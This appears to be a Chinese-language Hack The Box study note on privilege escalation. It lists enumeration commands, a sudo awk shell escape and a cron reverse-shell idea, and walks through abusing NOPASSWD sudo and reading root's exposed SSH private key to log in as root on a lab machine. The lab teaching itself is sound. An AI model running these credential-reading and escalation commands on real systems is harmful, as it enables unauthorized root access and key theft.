---
course: HTB
title: 權限提升（Privilege Escalation）— 技術筆記與實戰
week: 1
date: 2026-07-22
tags:
  - HTB
  - Privilege Escalation
  - Linux
  - sudo
  - SSH
  - chmod
  - 滲透測試
summary: 從低權限 shell 到 root 的實戰演練 — 列舉、sudo 濫用、SSH 金鑰偷取，詳細解說每一步驟的原理。
---

## 概述

取得初始 shell 後，通常只有低權限（如 `www-data`）。**權限提升（Privilege Escalation, PE）** 就是找本地漏洞爬到 `root`。

PE 類型：
- **水平**：user A → user B
- **垂直**：低權限 → `root` / `SYSTEM`

---

## 列舉（Enumeration）

PE 成功與否 90% 取決於列舉是否完整。

### Linux 快速檢查

```bash
uname -a                    # 核心版本
id; whoami                  # 當前使用者
sudo -l                     # sudo 權限（最優先）
find / -perm -4000 -type f 2>/dev/null   # SUID
cat /etc/crontab            # 排程任務
ss -tlnp                    # 監聽埠
cat ~/.bash_history         # 歷史指令
cat /root/.ssh/id_rsa       # SSH 私鑰
```

### Windows 快速檢查

```cmd
systeminfo
whoami /priv
whoami /all
net user
schtasks /query /fo LIST /v
wmic product get name,version
```

### 自動化腳本

| 腳本 | 平台 | 說明 |
|---|---|---|
| [LinPEAS](https://github.com/carlospolop/PEASS-ng) | Linux | 色彩標示風險等級 |
| [WinPEAS](https://github.com/carlospolop/PEASS-ng) | Windows | PEASS 系列 |
| [LinEnum](https://github.com/rebootuser/LinEnum) | Linux | 經典列舉 |
| [Seatbelt](https://github.com/GhostPack/Seatbelt) | Windows | C# 列舉 |

```bash
# LinPEAS 執行範例
./linpeas.sh
# 紅/黃 = 高風險，紅 = 需檢查，藍 = 有 console 的使用者
```

> ⚠️ 腳本會產生大量 log，可能觸發 EDR/AV。生產環境建議手動列舉。

---

## 常見 PE 手法（簡要）

| 手法 | 關鍵指令 | 參考 |
|---|---|---|
| **Kernel exploit** | `uname -a` → `searchsploit` | DirtyCow (CVE-2016-5195) |
| **Sudo 濫用** | `sudo -l` → [GTFOBins](https://gtfobins.github.io/) | `sudo awk 'BEGIN {system("/bin/sh")}'` |
| **SUID** | `find / -perm -4000` | GTFOBins |
| **Cron job** | `ls -la /etc/crontab` | 寫入 reverse shell |
| **曝露憑證** | `cat config.php`、`cat .bash_history` | 密碼重用檢查 |
| **SSH 金鑰** | `cat /root/.ssh/id_rsa` | 本筆記實戰重點 |

> Windows 對應工具：[LOLBAS](https://lolbas-project.github.io/)

---

## HTB 實戰演練（步驟詳解）

### 情境

已取得 `user1` 的 shell，目標是拿到 `root` 權限。

---

### Step 1 — 列舉 sudo 權限

Linux 的 `sudo` 允許特定使用者以其他使用者身份執行指令。`sudo -l` 列出**當前使用者**被允許執行的指令：

```bash
user1@target$ sudo -l
User user1 may run the following commands on target:
    (user2) NOPASSWD: /bin/bash
```

**解讀輸出：**
- `(user2)` → 可以**以 user2 的身份**執行指令
- `NOPASSWD` → 執行時**不需要輸入密碼**
- `/bin/bash` → 被允許執行的**只有這個程式**

> 如果沒有 `NOPASSWD`，sudo 會要求輸入 user1 的密碼，而我們通常不知道。

---

### Step 2 — 以 user2 執行 bash

因為被允許以 user2 跑 `/bin/bash`，用 `-u` 指定身份：

```bash
user1@target$ sudo -u user2 /bin/bash
```

**這代表什麼？** 這個 bash 的 owner 是 user2，所以執行的所有指令都掛 user2 身份。

確認身份並找 flag：

```bash
user2@target$ whoami
user2

user2@target$ cat /home/user2/flag.txt
HTB{us3r_fl4g}
```

**為什麼能找到 flag？** 因為現在是 user2，當然能讀自己家目錄下的檔案。但還不是 root，需要繼續往上爬。

---

### Step 3 — 偷 Root 的 SSH 私鑰

Linux 的 SSH 私鑰預設放在 `/root/.ssh/id_rsa`。如果這個檔案的權限設錯（例如 group 或 other 有 read），低權限使用者就能直接讀取。

檢查看看：

```bash
user2@target$ cat /root/.ssh/id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn
...
-----END OPENSSH PRIVATE KEY-----
```

**為什麼這能讀？** 正常情況下 `/root/.ssh/` 只有 root 能讀。但這台靶機刻意設定錯誤權限，讓我們可以直接 `cat`。

把整段金鑰內容（含 `-----BEGIN` 到 `-----END`）複製到剪貼簿。

> 如果是 Windows 受害者，檢查 `C:\Users\<user>\.ssh\id_rsa` 或 `C:\ProgramData\ssh\administrator_rsa`。

---

### Step 4 — 在攻擊機設定私鑰

回到攻擊機（你的 Kali/Parrot），建立金鑰檔案：

```bash
$ cd ~/Desktop
$ touch id_rsa
$ vim id_rsa
```

在 vim 中貼上金鑰內容（`:set paste` 避免自動縮排搞亂格式），存檔離開（`:wq`）。

---

### Step 5 — chmod 600 解密

**這步最重要，也是最常忘記的一步。**

```bash
$ chmod 600 id_rsa
```

**`chmod 600` 是什麼意思？**

| 數字 | 二進位 | 權意義 |
|---|---|---|
| **6** (owner) | 110 | `r`ead(4) + `w`rite(2) = 6 |
| **0** (group) | 000 | 無權限 |
| **0** (others) | 000 | 無權限 |

所以 `600` = 只有檔案擁有者可以**讀和寫**，group 跟其他人都不能碰。

**為什麼 SSH 要求 600？**

SSH 客戶端在載入私鑰前會先檢查檔案權限。如果發現 group 或 others 有任何權限（哪怕只是 read），就會**直接拒絕使用該金鑰**：

```bash
$ ssh root@10.10.10.10 -i id_rsa
@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@
@         WARNING: UNPROTECTED PRIVATE KEY FILE!          @
@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@
Permissions 0644 for 'id_rsa' are too open.
It is required that your private key files are NOT accessible by others.
This private key will be ignored.
```

**為什麼要這麼嚴格？** 私鑰等於你的身份。如果別人能讀你的私鑰，就能假冒你登入任何信任該公鑰的伺服器。

> `touch` + `vim` 產生的檔案預設權限通常是 `644`（owner 可讀寫，group/others 可讀），**一定要記得改**。

檢查權限是否正確：

```bash
$ ls -la id_rsa
-rw------- 1 user user 1679 Jul 22 10:05 id_rsa
```

最左邊的 `-rw-------` 就是 `600` 的表示法。

---

### Step 6 — SSH 以 Root 登入

```bash
$ ssh root@<target_ip> -p <port> -i id_rsa
```

參數說明：
- `root@<target_ip>` — 用 root 身份連線
- `-p <port>` — 指定 SSH 埠（不一定預設 22）
- `-i id_rsa` — 指定要用哪把私鑰認證

成功的話：

```bash
root@target#
```

如果失敗，檢查：
1. `chmod 600` 做了嗎？
2. 金鑰內容有複製完整嗎？（含 `BEGIN` / `END` 行）
3. 金鑰有換行跑掉嗎？（vim 的 `:set paste` 可避免）
4. `-p` 埠號正確嗎？

---

### Step 7 — 取得 Root Flag

```bash
root@target# cat /root/flag.txt
HTB{r00t_fl4g}
```

完成 🎉

---

## 重點整理

| 觀念 | 說明 |
|---|---|
| **sudo -l 優先** | 永遠先檢查 sudo 權限，這是最快的捷徑 |
| **NOPASSWD 是禮物** | 不需密碼的 sudo 權限可直接利用 |
| **SSH 私鑰是 goldmine** | 讀到 `/root/.ssh/id_rsa` = 直接拿到 root shell |
| **chmod 600 是關鍵** | SSH 拒絕權限太開放的私鑰，養成習慣 |
| **列舉要全面** | 每台機器的弱點不同，sudo、SUID、cron、憑證、SSH 都要看 |

### 參考資源

- [GTFOBins](https://gtfobins.github.io/) — sudo / SUID 逃逸查詢
- [LOLBAS](https://lolbas-project.github.io/) — Windows 原生工具濫用
- [HackTricks PE Checklist](https://book.hacktricks.xyz/)
- [HTB Academy: Linux PE](https://academy.hackthebox.com/module/details/51)
